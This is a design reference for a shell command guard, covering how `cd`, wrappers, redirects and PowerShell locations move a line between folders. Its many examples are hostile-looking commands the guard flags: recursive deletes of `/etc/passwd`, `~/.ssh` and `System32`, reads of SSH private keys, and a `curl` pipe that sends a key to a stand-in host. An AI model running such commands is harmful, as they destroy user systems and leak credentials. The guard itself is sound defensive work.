# Where a line is

Part of [the shell guard's design](../shell.md).

This page covers how a line moves between folders. A `cd` moves the rest of
the line, and a later relative path is judged from where it moved to. When a
`cd` may not run or may fail, the line may be in more than one folder, and
each is judged. The page also covers wrappers that start a command in a
folder, redirects on a `cd`, PowerShell's locations, and devices.

## Read this first

This page is long: it is the reference for how a line moves between folders.
Each row says whether a newcomer reads the section in the first hour, or keeps it as reference for a change that touches its subject.
The text before the first section says which `cd`s reach the rest of the line: read it first.

| Section | What it holds | Read |
| --- | --- | --- |
| [A `cd` that may not run, or may fail](#a-cd-that-may-not-run-or-may-fail) | How a line in more than one folder is judged from each of them | First hour |
| [CDPATH and cdable_vars](#cdpath-and-cdable_vars) | A relative `cd` that looks its name up in other folders | Reference |
| [autocd](#autocd) | A command of one word that zsh or bash runs as a `cd` | Reference |
| [Devices in any folder](#devices-in-any-folder) | The names that are devices wherever the line is | Reference |
| [Wrappers that start a command in a folder](#wrappers-that-start-a-command-in-a-folder) | `env -C` and the like, their options, and redirects on a `cd` or a group | First hour |
| [A function whose body moves the line](#a-function-whose-body-moves-the-line) | A call to a function that runs a `cd`, and a folder that is not certain | Reference |
| [Locations in PowerShell, and pushd](#locations-in-powershell-and-pushd) | Location history and stacks, jobs, and `pushd` in a POSIX shell | Reference |
| [Devices, drives and variables that name a place](#devices-drives-and-variables-that-name-a-place) | PowerShell's devices by drive, rooted paths and drives | Reference |

A `cd` (or `pushd`, or `Set-Location`) moves the rest of the line. A later
relative path is judged from where it moved to.

Which `cd`s reach the rest of the line:

- A `cd` inside a subshell, or a nested script in a process of its own, does
  not.
- `eval` runs in this shell, so its `cd` does.
- So does the `cd` in a string PowerShell's `Invoke-Expression` runs (`iex
  'cd C:\Windows'`), since the session has one location.
- In a pipeline only zsh runs the last stage in this shell. But for a `cd`,
  any stage counts.

The variables a program reads (`TF_CLI_ARGS`, `npm_config_call`, `ZIPOPT`
and the rest) carry on the same way:

- What an `eval` or an `iex` sets stays set for the commands after it. That
  holds past the assignments and wrappers in front of the `eval` itself.
- cmd's `call set X=y` sets `X` as `set` does. That holds through each `call`
  in front of it, with its carets taken off.
- A script in a process of its own sets none.

Where a `cd` went is unknown when its target is. Then so is every relative
path after it.

A program may run a script in a folder of its own choosing, which the line
does not say. `git submodule foreach` runs its command in each submodule.
Such a script is read as after a `cd` to an unknown place. The rest of the
line is read from where it was.

## A `cd` that may not run, or may fail

A `cd` that may not run, or may fail, leaves the line in more than one
folder. A later relative path, a redirect and a reach are judged from each
of them. So the line is as risky as the worst of them.

A `cd` may not run in these places:

- behind `&&` or `||`;
- in a branch of an `if` or a `case`;
- in a loop or a function body;
- behind a wrapper;
- in a pipeline stage. A POSIX shell or cmd runs a stage in a process of its
  own, so the line stays where it was.

So each of these is a `delete` beyond the workspace:

- `cd /etc; true || cd /home/me/work/repo; rm -rf passwd`;
- `cd /etc; [ -d x ] && cd /home/me/work/repo; rm -rf ssh`;
- `false && cd sub; rm -rf ../x`;
- `cd sub | true; rm -rf ../x`.

A plain `cd` (or `pushd`, `Set-Location`, cmd's `cd`) to a folder that is
not there prints an error. The shell then runs the next command where the
line was. So the `cd` may leave the line there too. The exception is a `cd`
that only steps up (`cd ..`), which goes back through a folder the shell came
through. So these are a `delete`:

- `cd /etc && cd /home/me/work/repo/nonexist; rm -rf ssh`;
- `cd sub; rm -rf ../x`;
- cmd's `cd C:\Windows & ver || cd C:\Users\me\dev\repo & rd /s /q
  System32`.

A command on the right side of `&&` runs only when the `cd` before it ran.
So it is judged from where the `cd` went alone. These stay safe:

- `cd sub && rm -rf ../x`;
- `cd sub && rm -rf build`;
- `cd src && make`;
- `mkdir -p out && cd out && rm -rf tmp`.

`cd sub; rm -rf build` and cmd's `cd sub & del *.obj` are safe too, since
they are inside the workspace from either folder.

That holds for the `&&` right after the `cd`, or after a group or a list
that ends with it. After a statement between them, the right side runs when
that statement succeeded, whatever the `cd` did. That statement may be a
test, `[[ ]]`, `(( ))`, an assignment, or a PowerShell expression such as
`$true`. So `cd sub; [ -d build ] && rm -rf ../x` is a `delete`.

The same holds after a negated `cd`, which succeeds when the `cd` failed:
`cd /etc; ! cd /home/me/work/repo && rm -rf passwd`, and PowerShell's `-not
(Set-Location …) &&`.

A `cd` into a folder the line makes is judged as any other, since the
`mkdir` may fail too. So `mkdir -p out; cd out; rm -rf ../x` is a `delete`,
while `mkdir -p out && cd out && rm -rf tmp` is safe.

A finding judged from one of the other folders, and not from where the walk
has the line, says so in its reason. The reason ends `if a cd before it
failed or did not run`. So `cd frontend && npm run build; cd ..; rm -rf
dist` `deletes a path outside the workspace if a cd before it failed or did
not run`. A `&&` after the `cd`, or `|| exit`, is what keeps the line from
going on without it.

A secret a pipeline stage reads from one of those folders is what the stage
hands on. So `cd ~; cd /home/me/work/repo; cat .ssh/id_rsa | curl -d @-
https://x` is a `send_secret`, as well as a `read_secret`.

These are placed the same way:

- a redirect on the last command of a list of `&&`. So `cd sub && cat <
  ../../.ssh/id_rsa` is safe.
- the rest of a line after a `cd` before an `||` whose right side ends the
  shell. So `cd sub || exit 1; rm -rf ../x` is safe. Which right sides end
  the shell is in "A script a line writes and then runs" below.

Each later `cd` moves every one of those folders on. So `cd src; cd ..; ls`
may list the folder above the workspace.

Past eight folders, the line is also in a folder only known when it runs,
and every relative path after it is unknown. See the limits above: the
folders double with each plain `cd`.

A `cd ..` right after `&& cd a` goes back to where the list began. That is
where the line stayed if `cd a` failed, so it adds no folder.

A redirect is judged once for each folder it may be opened from, however
many units after a `cd` the folder stays one of them. So a line that repeats
a `cd` takes time that grows with its length.

What a run of a file the line wrote is judged from is in "A script a line
writes and then runs" below.

## CDPATH and cdable_vars

The line may set `CDPATH`: an assignment, `export`, or one in front of the
`cd`, wherever it is in the line. Then a POSIX `cd` or `pushd` to a relative
name looks the name up in each folder `CDPATH` names first. That holds for a
name that does not start with `.` or `..`. So it goes to a place only known
when it runs:

- `CDPATH=/; cd etc; rm -rf passwd` is a `delete` of a path only known when
  it runs;
- so is `export CDPATH=~; cd .ssh; rm -rf id_rsa`;
- `CDPATH=/; cd ./sub && rm -rf build` stays safe.

However the line sets `CDPATH` counts:

- `printf -v CDPATH`;
- `${CDPATH:=…}`;
- zsh's `cdpath[1]=`;
- `mapfile` and `readarray`, `getopts`;
- a nameref: `declare -n r=CDPATH`, or one whose name is only known when it
  runs, which may name `CDPATH`.

bash's `cdable_vars` and zsh's `cdablevars` count too, when the line turns
them on. That is `shopt -s cdable_vars`, `setopt CDABLE_VARS`, a word that
names it however zsh spells it, or an option only known when it runs. Then
`cd x` goes to the folder `$x` holds when there is no folder `x`. So `shopt
-s cdable_vars; x=/etc; cd x && rm -rf passwd` is a `delete` of a path only
known when it runs.

## autocd

zsh's `autocd` runs a command of one word as a `cd` to it. That happens when
the word names a folder and is no command zsh can run. bash's `autocd`
(`shopt -s autocd`) does the same in an interactive bash.

So once the line may have turned it on, some POSIX commands of one word are
read as a plain `cd` to the word. That `cd` may fail, so such a command
leaves the line in both folders (`Unit::autocd`, set in `Split::push`). It is a
command of one word that is all of these:

- written out;
- with no wrapper in front of it, but zsh's precommand modifiers that still
  look the word up as a command: `noglob`, `nocorrect`, `-`, `time` and `!`;
- not one of zsh's builtins or reserved words;
- not a function or an alias the line defines.

So `setopt autocd; /etc; rm -rf passwd` is a `delete` of `/etc/passwd`. So
are these:

- `setopt autocd; ..; rm -rf x`;
- `setopt autocd; noglob /etc; rm -rf passwd`;
- `setopt autocd; ~; rm -rf .ssh`.

And `setopt autocd; ~/.ssh; cat id_rsa` reads a key.

The `cd` looks through `CDPATH` and `cdable_vars`, as a written one does. So
`CDPATH=/; setopt autocd; etc; rm -rf passwd` and `setopt autocd cdablevars;
x=/etc; x; rm -rf passwd` are a `delete` of a path only known when it runs.

It counts however the line turns it on. That is read as `extendedglob` is
(`extended_glob::AUTO_CD`):

- `setopt autocd`, `AUTO_CD` or `auto_cd`, `unsetopt noautocd`;
- the letter `-J`: `set -J`, `setopt -J`, `unsetopt +J`;
- `set -o autocd`, `emulate zsh -o autocd`, `options[autocd]=on`;
- an option only known when it runs: `setopt $opt`;
- `source`, whose file the guard does not read;
- bash's `shopt -s autocd`, and `shopt -s` with a name only known when it
  runs (`shopt -s $o`);
- an `eval`, a `trap` or an alias that does, since they run in this shell;
- a shell started with it, which runs its script so: `zsh -o autocd -c`,
  `zsh -J -c`, `zsh --auto-cd -c`, `bash -O autocd -c`.

Turning it off is not read: once on, it stays on for the rest of the line.
The zsh shell reads it only from the commands it reads on its input. The
bash shell reads it only in an interactive shell. Either may be how the line is given, so the guard
does not ask how. So `bash -c 'shopt -s autocd; /etc; rm -rf passwd'` is a
`delete` too.

A function body, a loop, an alias's value or a trap's action may run after
the line turns it on, wherever it is written. So when the line turns it on
anywhere, the line is read again, with their commands of one word read so.
That is as for `extendedglob` (see [Extended
patterns](splitting.md#extended-patterns)). These are a `delete`:

- `f() { /etc; }; setopt autocd; f; rm -rf passwd`;
- `for i in 1 2; do /etc; setopt autocd; done; rm -rf passwd`;
- `trap '/etc; rm -rf passwd' EXIT; setopt autocd`.

A script in a process of its own turns it on for itself only. So `zsh -c
'setopt autocd'; /etc; rm -rf passwd` stays safe. So do these:

- `setopt autocd; src; ls`;
- `setopt autocd; src && rm -rf build`;
- `/etc; rm -rf passwd` without it.

## Devices in any folder

A device is the same in any folder. These names are devices:

- `$null`, `NUL`, `NUL:`, `CON`, `/dev/null`;
- the other names Windows keeps for one: `AUX`, `PRN`, `COM1` to `COM9`,
  `LPT1` to `LPT9`.

So a device is read as written, before the path is joined to where a `cd`
moved. So `cd $dir; python x.py > $null` and `cd $dir; python x.py > AUX`
write nothing. But `> out.txt` stays an overwrite of a file only known when
it runs. So do `> COM10` and `> AUX.txt`, which are files.

`\\.\NUL`, in any case, is the null device too. Anything else in the `\\.\`
namespace (`\\.\PhysicalDrive0`) stays a disk.

`$null` is the device only in PowerShell, and only as the null value itself.
In a POSIX shell it is the variable `null`, only known when it runs. In cmd,
and quoted in PowerShell (`'$null'`), it is a file name like any other,
joined to where the `cd` went.

## Wrappers that start a command in a folder

A wrapper or a runner may start its command in a folder its option names.
That moves that command, and only it. Its relative paths, the script it runs
and the code it is given are judged from that folder, as after a `cd` that
ran. The rest of the line is judged from where it was, so `env -C / true; rm
-rf etc` is safe.

The options read so are:

- `env -C DIR` (`--chdir`);
- `sudo -D` and `run0 -D` (`--chdir`);
- pnpm's `-C` and `--dir`;
- yarn's and bun's `--cwd`;
- uv's `--directory`;
- PowerShell's `Start-Process -WorkingDirectory`;
- `pwsh` or `powershell -WorkingDirectory`, for the script given with
  `-Command`;
- cmd's `start /d DIR` (`/dDIR`), which names the drive too;
- `wsl --cd DIR`, a Linux path (see [Wrappers and
  scripts](wrappers-and-scripts.md#wrappers-and-scripts)).

So `env -C ~ rm -rf .ssh`, `pnpm --dir ~ exec rimraf .ssh` and `start /d
C:\Windows cmd /c rd /s /q System32` are `delete`. But `env -C sub make` and
`start /d build cmd /c del x.obj` are safe.

When an option is given more than once, the last counts. A folder only known
when it runs makes the command's relative paths known only when they run.

### How each wrapper reads its options

Each is read the way its program reads its options.

`env` and `sudo` read theirs as `getopt_long` does:

- in a bundle: `env -iC DIR`, `sudo -nD DIR`;
- with the value joined: `-CDIR`;
- a long option by any prefix that names it alone: `env --ch DIR`, `sudo
  --chd DIR`.

`env -S STRING` (`--split-string`, also `-S'…'`) splits the string into
words, as `env` does. It reads them again as its own arguments, in its
place. So `env -S '-C / rm -rf etc'` is `delete`.

A `${NAME}` in the string, outside single quotes, is filled in from `env`'s
environment. So the word it stands in is only known when it runs: `env -S
'rm -rf ${HOME}'` deletes a path only known when it runs.

`env` refuses some strings: any other `$`, an escape it does not know, or a
quote left open. Such a string runs nothing, since GNU's and BSD's `env`
both stop there. It is still read as the shell line it looks like. So `env
-S 'rm -rf $HOME'` stays `delete`.

BSD's `env -P altpath`, and FreeBSD's `-L` and `-U user[/class]`, take a
value. So `env -P /bin -C / rm -rf etc` is `delete`.

`pwsh` takes any prefix of `-WorkingDirectory` from `-wo` on, and `-wd`. It
takes them also joined with a colon (`-wo:DIR`). It drops a second leading
dash before it matches a parameter, as pwsh does: `--wd DIR`, `--c`.

npm's and npx's `--prefix` (`-C`) is read as npm reads its options, so
`--prefi` too.

A cmd line reads what `bun --cwd DIR` starts as it reads what `bun` starts
without it.

### Options that name a project

Two options name a project rather than the folder the command runs in:

- `uv run --project DIR`;
- npm's and npx's `--prefix`, for what `npm exec` runs.

Whether the runner also starts the command there has changed between
versions. npm 11 runs it where the line is. So the command is judged from
both folders. So `npm --prefix a/b/c exec rimraf ../..` is `delete`, as is
`npm --prefix ~ exec rimraf .ssh`.

A project the runner sets up from a file is code it runs. A `Gemfile` is
Ruby that bundler evaluates, and uv builds a project with its build backend.
So a project named outside the workspace is `unknown`, `runs code from a
project file outside the workspace`, unless the line has a finding of its
own. Examples:

- `bundle exec --gemfile=/tmp/x/Gemfile`;
- `BUNDLE_GEMFILE=/tmp/x/Gemfile bundle exec`;
- `uv run --project /tmp/p`;
- `uv --directory /tmp/p run`.

It is judged with the directories, as an import of inline Python is. So
after `cd /tmp`, a relative one is outside too. One inside the workspace
gets the usual answer.

`rake` and `rails` (`spring rake`, `ruby bin/rake`) load the project of the
folder they run in: its `Rakefile` and `rakelib`, or the application. They
set up the project of `.`, as a runner with no option does. So `cd /tmp &&
rake` and `cd ~ && rails s` are `unknown` too. So they are after the `cd` of
a place only known when it runs. A Ruby's `-C` moves the folder: `ruby -C
/work/app bin/rake` is the project of `/work/app`.

The commands of `rails` that load no application set none up: `new`,
`plugin`, `version`, `help`, `-h`, `--help`, `--version`, and `rails` alone.

A runner with no such option sets up the project of where the line is, which
is judged the same. So `cd /tmp && bundle exec rake` and `cd /tmp && uv run
pytest` are `unknown`. So is every subcommand of bundle but `version`,
`help`, `config` and `init`, and none (`install`), with or without a
`--gemfile`. `uv tool run` sets up none.

A known limit: bundler and uv look for the project's file in the folders
above the one they run in too. The guard does not follow that. So a project
file in a folder above the workspace's, found from a folder of the
workspace, is not seen.

### A redirect on a `cd`

A redirect on a `cd` (`chdir`, `pushd`, `Set-Location`) is opened before the
command runs. So its file is placed from the folder the command starts in,
not the one it goes to:

- `cd sub < ../../.ssh/id_rsa` opens the same key `cat ../../.ssh/id_rsa`
  does (`read_secret`);
- `cd ../.. < .ssh/id_rsa` reads `<cwd>/.ssh/id_rsa`;
- `cd sub > ../x` writes `<cwd>/../x`.

The same holds in cmd (`cd sub > ..\x.txt`), and for `effect_paths`: `cd x <
f` lists `<cwd>/f`. The redirect of the next command is placed from where
the line now is.

What the shell expands for the `cd` itself is expanded before it runs too.
So what runs in these starts where the `cd` starts, not where it goes:

- a substitution in its words;
- its assignments;
- its redirects;
- its here-document or its here-string.

So these read the key (`read_secret`):

- `cd sub <<< "$(cat ../../.ssh/id_rsa)"`;
- `cd sub < <(cat ../../.ssh/id_rsa)`;
- `cd sub <<EOF`, with `$(cat ../../.ssh/id_rsa)` in its body;
- `cd "$(cat ../../.ssh/id_rsa)"`;
- `X=$(cat ../../.ssh/id_rsa) cd sub`.

But `cd sub <<< "$(cat ../../../.ssh/id_rsa)"` reads `<cwd>/../../../.ssh`,
which holds none. And `cd ~ <<< "$(rm -rf .ssh)"` deletes the workspace's
`.ssh`.

What runs after the `cd` is placed where it went: `cd sub $(true) && cat
../../.ssh/id_rsa` is safe. When the folder the `cd` starts in is not
certain (below), what it expands is read from every folder that may be it.
So `for i in 1 2; do cd .. <<< "$(cat ../.ssh/id_rsa)"; done` reads the key
on the second pass.

In a POSIX shell only a redirect on the command itself is read this way.
That includes a `cd` after `&&`, `||`, `|` or `!`: `ls && cd sub <
../../.ssh/id_rsa`, `cd ~ && cd sub < .ssh/id_rsa`. The grammar puts the
redirect on the whole list, and it is read as the last command's.

### A redirect on a group, a loop or a branch

The file a group, a loop, a branch or a subshell is redirected from is
opened before its body runs. So it is placed from the folder the line is in
when that statement begins. It is not placed from the one a `cd` in the body
leaves it in.

The statement may be the last command of a list: `cd ~ && { cat; } <
.ssh/id_rsa`, `cd ~ && while read l; do …; done < f`. The grammar puts the
redirect on the whole list. But the shell opens it after the commands before
it ran, so "when the statement begins" is after them. The folder and the
count of `cd`s are taken just before that last command, not before the list.
The redirect is on that last command only. So the key above is read from
`~`, and a `send_secret` pipe after it finds it.

A `cd` before it that may not have run makes the folder uncertain, as for a
`cd` above. That is a `cd` after `||`, or on the right side of `&&` or `||`.
A plain `cd` that may have failed does not, when the last command is after
the `&&` that follows it. That command then does not run.

A pipeline's last stage starts where the pipeline starts. So `cd ~ | { cat;
} < .ssh/id_rsa` opens the file from the folder the line is in.

Examples:

- `{ cd sub; cat; } < ../../.ssh/id_rsa` and `while read l; do cd sub; done
  < ../../.ssh/id_rsa` open the same key `cat ../../.ssh/id_rsa` does
  (`read_secret`);
- `{ cd sub; ls; } > ../x` writes `<cwd>/../x`;
- `{ cd ../..; cat; } < .ssh/id_rsa` reads `<cwd>/.ssh/id_rsa`;
- `{ cd ../..; ls; } > x` writes `<cwd>/x`.

What a here-string or a here-document on such a statement runs is expanded
before the body too. So it is read from the folders the redirect would open
its file from, not from where the body left the line:

- `if true; then cd sub || exit; fi <<< "$(rm -rf ../x)"` deletes
  `<cwd>/../x`, and so does the same with a here-document;
- `while read l; do cd ../..; done <<< "$(cat .ssh/id_rsa)"` reads the
  workspace's `.ssh`, which holds no key of the user's.

The grammar reads no here-string on a group (`{ cd sub; } <<< x`), and such a
line is `unreadable`.

When that folder is not certain, the redirect is placed from every folder
that may be it, as for a `cd` above:

- from where the line is when the statement ends too, if the statement is in
  a loop or a function body;
- from where the line began too, if an earlier `cd` may not have moved it.

A `cd` in the body may not have run. It may be in a branch of an `if` or a
`case`, or in a loop body. It may be after `&&` or `||`, or on the left of
`||`. It may be in a pipeline stage, or behind a wrapper. That leaves the
line in a folder that is not certain. The redirect itself still opens from
where the statement began. But the line may end there or where the `cd` took
it. So a later run of a file it wrote is judged from both folders. That is
as after any `cd` that may not have run (see "A script a line writes and
then runs" below).

These may run the `x.sh` they wrote when the `cd` did not run, so they are
`unknown`, as the same `cd` at the top level is:

- `if false; then cd sub; else echo x; fi > x.sh; bash x.sh`;
- `{ echo x; false && cd sub; } > x.sh; bash x.sh`;
- `for i in $l; do cd sub; echo x; done > x.sh; bash x.sh`.

So are `{ cd sub; echo x; } > x.sh; bash x.sh` and `if true; then cd sub; fi
> x.sh; bash x.sh`. Their plain `cd` may have failed and left the line where
it wrote `x.sh`. But `{ cd sub; echo x; } > x.sh && cd sub && bash x.sh`
runs `sub/x.sh` and stays safe.

An `if` whose condition is `true` or `:` alone, with no `elif` or `else`,
runs its body. So a `cd` in it is not one that may not have run. That holds
unless a function of that name is defined, or the line has an `alias`,
`enable` or `disable`, which can change what the name stands for. That is
all it changes. For the option, a function definition, and where a later
`cd` starts, it is a branch like any other `if`.

After such a statement a later `cd` moves the line on from both folders. So
these may run the script they wrote:

- `{ echo x; false && cd sub; } > x.sh; cd ..; bash x.sh`;
- `{ false && cd s; } > x0.sh; false && cd t; bash x0.sh`, where each `cd`
  may not have run.

## A function whose body moves the line

A redirect on a call to a function whose body moves the line is opened
before the body runs as well: `f() { cd sub; }; f < ../../.ssh/id_rsa`. It
is opened from the folder the line is in when the function is called.

The walk applies the body's `cd` once, where the function is defined. So it
cannot name that folder after the definition, unless nothing has moved the
line since. It places the redirect from the folder the function was defined
in, and from where the line is when the redirect is read, when all of these
hold:

- no `cd` was read between the definition and the call;
- the function was not called before;
- the line was surely where the definition was read.

Otherwise the folder is only known when it runs. The line is then `unknown`
for a name relative to the folder. Such cases are:

- `f() { cd sub; cat; }; cd x; f < ../../../.ssh/id_rsa`;
- `f; f < …`;
- `ls || cd a; f() { …; }; f < …`;
- a call in a loop;
- a call to a function that calls one that moves the line.

A redirect that names no relative path (`2>&1`, `>&2`, `> /dev/null`,
`~/x`) is placed from where the line is.

A `cd` that never reaches the line does not count as the body moving it.
One in a subshell `( … )` or a `$( … )` does not move the statement. So
`for d in */; do (cd "$d" && make); done > ../log` opens `../log` from where
the line is.

Some `cd`s may or may not reach the line, so the walk counts them as moving
it:

- a `cd` behind `command`, `builtin` or `time`;
- one in any stage of a pipeline, since zsh runs the last in this shell;
- one in the background;
- one behind `env` or `nohup`.

A function with one is a function that moves the line. So these are read
like the same with a plain `cd`:

- `f() { command cd sub; cat; }; f < ../../.ssh/id_rsa`;
- `f() { cd sub & cat; }; f < ../../.ssh/id_rsa`;
- `f() { cd sub | cat; }; f; f > log`.

A redirect placed from the folders of more than a few dozen functions that
move the line, each defined in another folder, is `unknown`. It is not
judged from each of them.

A later definition of a function that the line surely runs in its own shell
replaces the earlier one of the same name. So a name defined many times is
read once, and is `unknown` once, however many calls reach it.

A definition that may not run there is kept beside the earlier one, since
the earlier one may be the function a call reaches. Such definitions stand
in these places:

- the right side of `&&` or `||`;
- a branch of `if` or `case`;
- a loop or a function body;
- the background;
- a subshell `( … )`, a `$( … )` or `<( … )`;
- a pipeline stage;
- a script in a process of its own: `bash -c`.

So these are `unknown`:

- `f() { :; } > .bashrc; cd ~; false && f() { cd .; }; f`;
- `… ; (f() { cd .; }); f`;
- `… ; f() { cd .; } & f`.

And `f() { echo x; } > .bashrc; cd ~; f() { cd .; }; f` is not.

A line may define more than a few hundred functions that move the line, or
whose definition is redirected. A name defined again counts again, kept or
replaced. Such a line is `unknown`, and says so once, instead of being
placed from where each function was defined.

A redirect written on the definition itself is opened at each call, before
the body: `f() { cd sub; cat; } < ../../.ssh/id_rsa`. So it is placed like a
group's, from the folder the line is in where the function is defined. It is
not placed from where the body ends. A name relative to the folder (not
`/dev/null`, `~/x` or `2>&1`) is `unknown` too, when a call reaches it in
these ways:

- after a `cd`;
- in a second call of a function that moves the line;
- in a call in a loop that later moves the line;
- from a definition the line may not have reached.

### PowerShell's `$()` in arguments

In PowerShell a `$()` in a command's arguments runs in the session before
the command. So what it runs is read from where the command starts:
`Set-Location $(Get-Content ..\..\.ssh\id_rsa)` reads the key. A redirect
inside it is read from where the line is there.

Such an argument may move the session itself: `cd $(cd ..\..; 'x' > y.txt;
'sub')`. Then the arguments that follow run where it left the session,
before the command too. So `cd ~ $(cd sub) $(Remove-Item -Recurse .ssh)`
removes the `.ssh` in `sub`.

A redirect that follows that argument is read from both folders. So
`Set-Location $(cd ..\..; 'sub') > x.txt` writes two folders up, or where
`sub` is from there, since the session ran the argument before it opened the
file.

Once all the arguments are read, the command moves the session on from
where the argument left it. It may fail and leave the session there. So
what follows the command is read from both folders.

### When the folder a `cd` starts in is not certain

The folder a `cd` starts in is not always certain. The redirect is then
placed from both places: the one the `cd` starts in, and the one it goes
to. So either can make the line risky. It is not certain in two cases.

**The `cd` is in a loop or a function body.** That runs again from where the
last pass left the line:

- `for i in 1 2; do cd .. > x; done` writes `<cwd>/../x` on the second pass;
- `f() { cd .. > x; }; f; f`;
- in PowerShell: `foreach`, `ForEach-Object`, `while`, `for` and
  `function`.

The guard does not count a loop's passes. So a loop whose `cd` goes on from
where it is also opens the redirect from a folder only known when it runs,
as in "Function bodies and loops" above. So `for i in 1 2; do cd sub >
out.txt; done` is an `overwrite` of a file only known when it runs.

**An earlier `cd` may not have moved the line.** That `cd` ran in one of
these places:

- in a pipeline stage, or in the background;
- on the right of `&&` or `||`;
- in a branch of an `if`, `case` or `switch`, or a `try`;
- on the left of `||`. Not one whose right side ends the shell, `cd s ||
  exit`: see "A script a line writes and then runs" below.
- through a wrapper that runs it as a program or in a shell of its own, such
  as `env`, `nohup`, `timeout`, `coproc` or cmd's `start`.

Examples are `cd sub || cd .. > ../x`, `if false; then cd sub; fi; cd .. >
../x` and `env cd sub; cd .. > ../x`. The same holds in PowerShell and cmd.

Only a `cd` after one of those is read this way. A redirect on a `cd` that
follows a plain `cd` and `;` is placed from where the line is.

## Locations in PowerShell, and pushd

In PowerShell, `cd -` and `cd +` go back or forward in location history. So
the place is only known when it runs.

A PowerShell session has one location, whatever scope a block runs in. Some
of what moves it is not a `cd` the line shows. Then the place, and every
relative or rooted path after it, is only known when it runs. That is so
after these:

- a script block or a script run by a name only known when it runs: `& $b`,
  `. $b`, `& (Get-Command f)`. A block written out (`& { … }`) is read where
  it stands.
- an `Invoke-Expression` of a string not written out: `iex $s`, `iex "cd
  $d"`, a download;
- the process's own folder set by `[Environment]::CurrentDirectory = …` or
  `[IO.Directory]::SetCurrentDirectory`. A .NET call and a program the
  session starts may take that folder.

A method of `$ExecutionContext.SessionState.Path` is the cmdlet it stands
for, read with the string it is given:

- `SetLocation('C:\Windows')` is `Set-Location C:\Windows`;
- `PushCurrentLocation`, `PopLocation` and `SetDefaultLocationStack` are the
  stack steps below.

Called on anything else, such as a variable that may hold the paths, the
place and the stack are only known when it runs.

### The location stacks

`Set-Location`, `Push-Location` and `Pop-Location` are read by their own
parameters. So the value of `-StackName` is not the folder: `Push-Location
-StackName s C:\Windows` goes to `C:\Windows`. A `Push-Location` with no
path saves where the line is, and stays there. A `Set-Location -StackName
s` only picks the stack the others use when not given one.

The line keeps the folders `Push-Location` saved, on each stack by name. So
a `Pop-Location` goes back to the last one saved on its stack. It also goes
to every other folder the line may have been in then. So `Push-Location src;
Pop-Location; Remove-Item -Recurse build` deletes `<cwd>\build`.

Only a step the line is certain to take, in order, is kept. A `Pop-Location`
goes to a place only known when it runs after any of these:

- a step that may not run, or may run again. That is a step in a branch, a
  loop or a function body, or on the right of `&&` or `||`. It is also one
  behind a wrapper, or in an action that runs later.
- a block or a script the guard does not read that may move the line (`&
  $b`, `iex $s`), which may save or take a folder too;
- a `Pop-Location` of a stack the line did not fill, which holds what the
  session saved before the line;
- a `Pop-Location` of a stack only known when it runs;
- a location cmdlet in a later stage of a pipeline. It runs once for each
  item, and may take its folder and its stack from each: `Import-Csv s.csv |
  Pop-Location`.
- a location cmdlet given an argument that does not bind, which stops it
  before it does anything. That is `Pop-Location -WhatIf`, `Pop-Location x`,
  `Push-Location -Foo x`, an unknown or ambiguous parameter, a value
  parameter with no value, more folders than it takes, or a splat.
- a function or an alias the line defines named as one of them (`function
  Pop-Location { }`, `Set-Alias popd Get-Date`);
- an alias whose name is only known when it runs (`Set-Alias $n …`,
  `Import-Alias`), which may stand in for one of them.

A process or a runspace of its own starts with empty stacks. That is a
job's block, a thread job's, a `ForEach-Object -Parallel` block, or a nested
`pwsh -Command`. So a `Pop-Location` there takes nothing the line saved, and
goes to a place only known when it runs. So `Push-Location C:\Windows;
Start-Job { Pop-Location; Remove-Item -Recurse System32 }` deletes
`C:\Windows\System32`. The line's stacks are as they were after it.

### Jobs

The blocks of `Start-Job` run in a process of their own. So a `cd` in them
does not move the line. They start in their `-WorkingDirectory`, joined to
where the line is. So `Start-Job -WorkingDirectory ~ { Remove-Item -Recurse
.\build }` deletes `~\build`. When the job names no folder, they start where
the line is, as PowerShell 7 starts them. Windows PowerShell 5.1 starts such
a job in `~\Documents`, which the guard does not read.

The blocks are read after the rest of the command. The session runs the
command's arguments and redirects before the job starts.

A job may have more than one block, and one of them may move. Which runs
first is not read. `-InitializationScript` runs before the block, wherever
it is written. So every path in them is only known when it runs.

### pushd in a POSIX shell

In a POSIX shell `pushd` has options before its folder, as `cd` has, and
none of them is the folder:

- `-L` and `-P` are skipped. So `pushd -P ~/.ssh && cat id_rsa` reads
  `~/.ssh/id_rsa`, a secret, like `cd -P ~/.ssh`.
- `-n` changes the stack of folders without moving. So `pushd -n ~/.ssh &&
  cat id_rsa` reads `<cwd>/id_rsa`, and lists no option as a path.
- `--` ends the options.

Where a `pushd` goes is only known when it runs in these cases, and every
relative path after it is unknown too:

- it has no folder: `pushd` alone swaps the top of the stack;
- a stack index: `+1`, `-1`;
- `-`, the folder before;
- a word only known when the line runs, before the folder;
- an option the guard does not know: `-q`, `--help`.

## Devices, drives and variables that name a place

In PowerShell a bare `NUL` or `CON` is the device only on the file system.
(`Temp:` is a drive of the file system.) Elsewhere it is an ordinary item
name. That is after a `cd` to one of these:

- the registry, `Env:`, `Variable:`, `Function:` or `Cert:`;
- a drive the line makes with `New-PSDrive`;
- a place only known when it runs, which may be a registry key.

There, deleting, moving or changing it changes the item of that name:
`Remove-Item NUL`, `Move-Item NUL x`, `Set-ItemProperty NUL`, `New-Item
NUL`. A bare name is joined to where the `cd` went, like any other.

Writes by a file system path fail in such a provider, and stay harmless:
`> NUL`, `Out-File NUL`, `Tee-Object NUL`, `Invoke-WebRequest -OutFile NUL`.

`Set-Content`, `Add-Content` and `Clear-Content` do not fail. The `Env:`,
`Variable:`, `Function:` and `Alias:` providers take content. So `cd
Function:; Set-Content NUL ...; NUL` defines and runs a function named
`NUL`. These are judged as an item of the folder, like a delete. So is the
destination of `Copy-Item` and `Move-Item`, which in the registry is a key.

A `$null` destination of those is no destination, so the item goes to the
folder the line is in. So does a `$null` or missing path of `New-Item`. With
`-Name` the path is optional, and the item is `Path\Name`. That is judged as
one path, so a `..` in the name is applied. A device path (`NUL`, `CON`) is
never the item itself. `$null` is the null value in any provider.

### Rooted paths and drives

In PowerShell a rooted path with no drive (`\x`, `/x`, as in `cd \`) is on
the drive or share of the folder before it:

- after `cd HKCU:\Software\Foo` it is `HKCU:\x`;
- after `cd Function:` it is `Function:\x`;
- after `cd \\server\share\x` it is `\\server\share\x`.

`\\?\UNC\server\share\x` and `\\?\C:\x` are read for the share and the drive
they name. Another `\\?\` or `\\.\` folder has no root the guard reads, so
the path is only known when it runs.

A rooted path is on the file system only when the folder before it is: a
disk, a share, or no earlier `cd` at all. When that folder is only known
when it runs, so is the rooted path. So it is when the folder is a provider
path with no drive (`Registry::HKEY_CURRENT_USER\...`).

